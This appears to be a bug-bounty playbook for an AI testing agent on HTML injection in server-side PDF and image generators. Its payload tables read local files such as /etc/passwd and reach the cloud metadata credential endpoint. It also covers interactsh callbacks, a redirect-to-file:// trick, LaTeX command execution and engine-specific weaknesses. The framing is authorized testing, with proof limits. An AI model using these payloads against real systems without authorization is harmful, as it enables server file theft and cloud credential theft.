---
name: server_side_rendering
description: Injection into server-side HTML renderers — PDF/image/export generators (wkhtmltopdf, headless Chrome, PhantomJS, WeasyPrint, Prince, DomPDF) turned into SSRF, local file read and cloud-metadata theft
---

# Server-Side HTML Rendering (PDF/Image Generators)

When the server renders HTML you influence — invoices, reports, tickets,
resumes, certificates, "export to PDF", link previews, screenshots, OG images —
the renderer is a browser running **inside their network**. HTML injection there
is not cosmetic: it is SSRF, file read and sometimes code execution.

## Attack surface

- Export/download buttons producing PDF/PNG/DOCX: invoices, statements, reports, receipts, tickets, résumé builders, e-signature documents, analytics exports.
- Fields that end up in the document: names, addresses, company name, notes, line items, custom templates, uploaded HTML/Markdown/SVG, URL-to-PDF features.
- Screenshot/preview services ("generate thumbnail of this URL").

## Detection — probe and signal

Inject into each field that appears in the rendered output, generate the
document, and **open the result** (PNG/JPEG output: `view_image`). There is no `pdftotext` in the sandbox:
open the PDF URL in the browser tool and screenshot it, or pull the text and
any embedded attachment out of the streams in Python:

```python
import re, sys, zlib
raw = open(sys.argv[1], "rb").read()
for m in re.finditer(rb"stream\r?\n(.*?)\r?\nendstream", raw, re.S):
    try: data = zlib.decompress(m.group(1))
    except zlib.error: data = m.group(1)
    if re.search(rb"bz1|root:|BAZ|JS:", data): print(data[:2000])
```

(Text in a PDF is often split into `(b) Tj (z1) Tj` runs: search for short
markers, or render in the browser when the grep finds nothing.)

| Step | Payload | Signal |
|---|---|---|
| 1. HTML rendered? | `<b>bz1</b><i>bz2</i>` | bold/italic text in the PDF rather than literal tags |
| 2. Fetches resources? | `<img src="https://<interactsh-host>/img">`, `<link rel=stylesheet href=...>` | callback from the target's IP; `User-Agent` names the engine (`wkhtmltopdf`, `HeadlessChrome`, `WeasyPrint`, `PhantomJS`, `Prince`) |
| 3. Runs JavaScript? | `<script>document.write('JS:'+navigator.userAgent+':'+location.href)</script>` | text appears — engine executes JS; `location.href` shows `file://` or internal URL |
| 4. Local files | `<iframe src="file:///etc/passwd" width=800 height=800>`, `<embed src=...>`, `<object data=...>`, `<link rel=attachment href="file:///etc/passwd">` (WeasyPrint attaches it to the PDF) | file content in the document or as a PDF attachment |
| 4b. JS file read | `<script>x=new XMLHttpRequest();x.onload=function(){document.write(this.responseText)};x.open("GET","file:///etc/passwd");x.send();</script>` | content written |
| 5. Internal SSRF | `<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">`, `http://localhost:port/`, internal hostnames | metadata/internal page rendered → see `ssrf`, `cloud/aws` |
| 6. Redirect trick | point `<img>`/`<iframe>` at a server that 302s to `file://` or `http://169.254.169.254/` | bypasses scheme filters on the input. Needs a public server you control (interactsh cannot redirect, and the sandbox is not reachable from the internet): if you have none, report steps 2–5 and name this escalation |

Engine notes:

| Engine | Notes |
|---|---|
| wkhtmltopdf (old Qt WebKit) | JS on by default, `file://` readable unless `--disable-local-file-access`; very common in PHP/Ruby/Python stacks (`snappy`, `wicked_pdf`, `pdfkit`) |
| Headless Chrome / Puppeteer / Playwright | JS on; `file://` blocked from http origins, but readable if the page itself is loaded from `file://` or with `--allow-file-access-from-files`; DevTools port exposure; SSRF always |
| PhantomJS | old WebKit, JS on, `file://` usually readable |
| WeasyPrint | no JS; `<link rel=attachment>` and `url()` fetches give SSRF and file embedding |
| DomPDF (PHP) | no JS by default; `isRemoteEnabled` SSRF; old versions RCE via font cache (CVE-2022-28368) |
| Prince / iText / Flying Saucer | resource fetches → SSRF; XXE in XHTML inputs (`xxe`) |
| LaTeX-based | `\input{/etc/passwd}`, `\write18` — `search_payload_reference(query="latex", topic="latex_injection")` |

When markup is escaped, try contexts the template doesn't escape: CSS fields
(`background:url(http://...)`), SVG uploads, Markdown, filenames, and HTML
attributes (`" onerror=...`). Reference:
`search_payload_reference(query="pdf generator ssrf")`.

## Real-world patterns

`search_disclosed_reports(query="pdf export html injection")`, `query="wkhtmltopdf"`, `query="pdf ssrf"`:

- Visma #809819 — HTML injection in PDF export led to local file read.
- Many invoice/report generators chain this to AWS metadata credentials — search `query="pdf metadata credentials"`.

## Proof standard

- The input request, the generated document (screenshot or extracted text) showing rendered markup, and the escalation evidence: interactsh callback with the engine user-agent, a harmless local file (`/etc/hostname`, `/etc/passwd`), or metadata **role name** (stop before fetching credentials unless the program allows it).
- Note who can trigger generation and whose documents it affects (self-only exports are lower impact unless the renderer reaches internal resources — SSRF impact holds regardless).

## Anti-patterns

- Reporting "HTML injection in PDF" with only bold text rendered and no fetch/file access.
- Pulling real cloud credentials or sensitive files beyond the proof.
- Forgetting cached documents: regenerate after each payload change.
